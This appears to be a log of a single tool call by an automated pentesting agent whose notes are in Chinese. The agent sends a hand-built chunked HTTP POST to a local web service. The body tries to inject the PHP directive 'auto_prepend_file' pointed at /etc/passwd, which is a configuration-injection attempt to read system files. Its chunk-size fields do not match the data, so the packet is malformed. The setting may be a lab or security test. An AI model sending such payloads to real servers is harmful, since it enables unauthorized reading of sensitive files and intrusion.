# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试chunked body嵌入php_value指令

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 观察是否触发配置变更或差异响应","directly_call_identifier":"chunked_php_value_injection","directly_call_tool_name":"send_http_request_packet","directly_call_tool_params":{"context-line":5,"https":"no","match-request":"no","redirect-times":0,"timeout-seconds":10},"human_readable_thought":"测试chunked body嵌入php_value指令","packet":"POST /post.php?id=EternalBlue HTTP/1.1\r\nHost: 127.0.0.1:32798\r\nTransfer-Encoding: chunked\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n1a\r\nphp_value auto_prepend_file\r\n1a\r\n /etc/passwd\r\n0\r\n\r\n"}
```

